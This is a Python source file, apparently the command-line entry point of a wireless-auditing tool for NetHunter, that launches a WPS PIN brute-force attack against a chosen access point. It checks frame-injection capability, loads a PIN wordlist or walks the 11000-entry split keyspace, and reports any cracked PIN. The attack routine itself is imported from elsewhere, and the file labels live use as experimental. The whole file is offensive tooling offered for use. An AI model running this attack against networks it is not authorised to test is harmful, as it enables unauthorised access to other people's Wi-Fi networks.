"""WPS PIN brute-force attack command.

Launches an in-house WPS PIN attack against a target AP.  Requires monitor
mode and injection capability (e.g. an ath9k USB adapter on NetHunter).

Usage::

    atwa-nh wps-attack --iface wlan1 --bssid aa:bb:cc:dd:ee:ff --duration 120
"""

from __future__ import annotations

import argparse
import sys

from ..wps import run_wps_attack, validate_pin
from ._common import resolve_capability


def _load_pins(path: str) -> list[str]:
    pins: list[str] = []
    with open(path, encoding="utf-8") as handle:
        for line in handle:
            pin = line.strip()
            if pin and validate_pin(pin):
                pins.append(pin)
    return pins


def main(args: argparse.Namespace) -> int:
    cap = resolve_capability(args)

    if not cap.can_inject:
        print(
            f"error: {cap.iface} cannot inject frames (WPS attack requires injection)",
            file=sys.stderr,
        )
        return 1

    pins: list[str] | None = None
    if getattr(args, "pins", None):
        pins = _load_pins(args.pins)
        if not pins:
            print(f"error: no valid PINs found in {args.pins}", file=sys.stderr)
            return 1
    else:
        pins = None  # keyspace mode: default/derived PINs, then the 11000 split
        print(
            "[info] no wordlist: using the two-phase 11000-entry keyspace "
            "(default PINs first, then first-half then second-half)",
            file=sys.stderr,
        )

    src_mac = cap.iface  # placeholder; real implementation reads iface MAC
    from ..capture import local_mac

    try:
        src_mac = local_mac(cap.iface)
    except OSError as exc:
        print(f"error: cannot read MAC for {cap.iface}: {exc}", file=sys.stderr)
        return 1

    print(
        "[experimental] live WPS attack is unverified on this hardware; "
        "the crypto/protocol core is tested, the on-air transport is not",
        file=sys.stderr,
    )
    scope = f"{len(pins)} PIN(s)" if pins is not None else "keyspace"
    print(
        f"[info] attacking {args.bssid} on {cap.iface} ({scope}, {args.duration:.0f}s)",
        file=sys.stderr,
    )

    def progress(message: str) -> None:
        print(message, file=sys.stderr, flush=True)

    result = run_wps_attack(
        bssid=args.bssid,
        src_mac=src_mac,
        iface=cap.iface,
        pins=pins,
        duration=args.duration,
        on_progress=progress,
    )

    for msg in result.messages:
        print(f"[info] {msg}", file=sys.stderr)

    if result.pin:
        print(f"CRACKED: WPS PIN = {result.pin}")
        return 0
    print("WPS attack completed: no PIN found", file=sys.stderr)
    return 1
